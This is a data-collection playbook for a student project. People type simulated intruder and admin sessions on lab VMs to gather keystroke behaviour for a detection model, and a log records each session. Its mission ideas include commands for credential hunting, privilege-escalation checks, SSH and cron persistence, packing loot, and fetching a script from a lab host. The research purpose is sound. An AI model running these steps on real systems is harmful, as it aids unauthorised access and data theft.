# Typing playbook: human sessions (student + one friend)

The login account is the label: everything typed as `intruder` or `deploy` is class `human`. No ledger, no clock
steps, nothing to log by hand except the small table at the end (who typed which session).

The model does **not** learn attack skill from you. It learns how a person behaves at a keyboard: typing speed,
typos, backspaces, pauses to read output, uneven gaps between commands. A beginner is fine; skilled attackers come
from the published datasets (Durand CTF, Švábenský) in Block 5.

## The plan

| Who | Sessions | Account | Days |
|---|---|---|---|
| You | 3 intruder missions + 2 owner missions | `intruder`, `deploy` | at least 3 different days |
| Friend 1 (`t2`, Sat 12-05) | 3–5 intruder missions | `intruder` | 1 day is fine |
| Friend 2 (`t3`, Sun 12-06) | 3–5 intruder missions | `intruder` | 1 day is fine |

One mission per session, 3–10 minutes each, then type `exit`.

## Rules (read once)

1. **Work the way you normally would.** Type short commands; paste a long one if that is what you would really do
   (people and attackers paste long commands from notes or cheat sheets). Just do not paste a whole list of commands
   at once: that is a script, not a person.
2. **Think and read** the output before the next command, as you would anyway. Do not rush, do not slow down on purpose.
3. **Mistakes are good data.** Typos, backspace, wrong paths, `command not found`: leave them in, fix them as you normally would.
4. **The commands below are ideas, not a script.** Use your own order, skip some, try your own.
5. **If a message asks you to run something** (on login, after `sudo`, inside a file): do what you would really do.
   Following it or ignoring it are both fine; that is what the bait measures.
6. **A session went wrong** (wrong account, test login, you pasted by mistake)? Just tell Claude the date and time;
   it goes into `excluded.csv`. Never use `intruder` or `deploy` to "just test the connection": use `kali`.
7. Your friend types on **your desktop** (the VMs are only reachable from it). Give them the mission card
   ([friend-card.md](friend-card.md)) and the password, not your commands. Let them work it out.

## How to log in (from the desktop, PowerShell)

```
ssh intruder@192.168.56.10
```
Password: the one you set. Owner sessions: `ssh deploy@192.168.56.10` (no password, your SSH key).

## Intruder missions (story: you found the `intruder` password in a leaked list)

**Mission 1 — Look around.** Who am I, what is this machine, what is on it?
Ideas: `whoami`, `id`, `hostname`, `uname -a`, `pwd`, `ls -la`, `ls /home`, `cat /etc/os-release`, `ps aux | head`

**Mission 2 — Treasure hunt.** Find passwords, keys or anything secret.
Ideas: `ls -la ~`, `cat` files that look interesting, `find / -name "*.env" 2>/dev/null`, `grep -ri password ~ 2>/dev/null`,
`cat /etc/passwd`, `ls -la /var/www`

**Mission 3 — Get root.** Try to become root or get more rights.
Ideas: `sudo -l`, `sudo -i`, `ls -la /etc/sudoers.d`, `find / -perm -4000 2>/dev/null | head`, `cat /etc/crontab`

**Mission 4 — Stay in (friend).** Try to leave yourself a way back in.
Ideas: `mkdir -p ~/.ssh`, `nano ~/.ssh/authorized_keys`, `crontab -l`, `crontab -e`, look at `~/.bashrc`

**Mission 5 — Take something (friend).** Find something worth stealing and try to pack it up.
Ideas: `ls -la /var/www/html`, `tar czf /tmp/loot.tgz <something>`, `ls -la /tmp`,
`wget http://192.168.56.20:8000/tool.sh` (it fails; fine)

(The friend can do missions 1, 2, 3 too: different person, different session.)

## Owner missions (you, as the admin of this server)

**Mission A — Morning check.** Is the server healthy?
Ideas: `uptime`, `df -h`, `free -h`, `systemctl status nginx`, `tail -n 30 /var/log/nginx/access.log` (may say permission denied),
`journalctl -u ssh --since today | tail`, `who`, `last | head`

**Mission B — Small maintenance.** Change something small.
Ideas: `apt list --upgradable`, `nano ~/todo.txt`, `ls -la /var/www/html`, `cat /var/www/html/index.html | head`,
`top` (quit with `q`)

As the owner you know the bait is fake: ignore bait messages and files, as a real admin would.
`deploy` has **no sudo** (checked 2026-12-04): `sudo` is refused and the sudo bait message appears. That is fine; ignore it.

## Who typed what (fill in after each session)

| Date | Time (about) | Who (me / friend) | Account | Mission |
|---|---|---|---|---|
| 2026-12-02 | 18:15 | me | intruder | live check (`ls`, `whoami`, `exit`) |
| 2026-12-02 | 18:42 | me | intruder | 1–3 mixed (look around, treasure hunt, root); long commands pasted |
| 2026-12-02 | 19:03 | me | deploy | A (morning check) |
| 2026-12-04 | 23:23 | me | deploy | B (small maintenance; sudo refused, bait ignored) |
| 2026-12-04 | 23:28 | me | deploy | C (did someone get in?; sudo refused, bait ignored) |
| 2026-12-05 | 21:46 | friend 1 | intruder | 1 (look around) |
| 2026-12-05 | 21:55 | friend 1 | intruder | 2 (treasure hunt; read notes-admin.txt) |
| 2026-12-05 | 22:00 | friend 1 | intruder | 3 (get root; no sudo -i) |
| 2026-12-05 | 22:02 | friend 1 | intruder | 4 (stay in; opened nano, short) |
| | | | | |
| | | | | |
| | | | | |
| | | | | |
| | | | | |

After a round, tell Claude; it copies the recordings, labels them and adds the typist from this table
(`me` = `t1`, friend 1 = `t2`, friend 2 = `t3` in `victim/logs/sessions/typists.csv`; names never go into the repo).

Still to type for the Block 4 target (6 typed human sessions on >= 3 days, >= 3 from `deploy`), as of 2026-12-04: 5 sessions on 2 days, `deploy` target met (3). Friends' `intruder` sessions on 12-05 and 12-06 meet the rest (6th session, 3rd day) and add typists `t2`, `t3`.
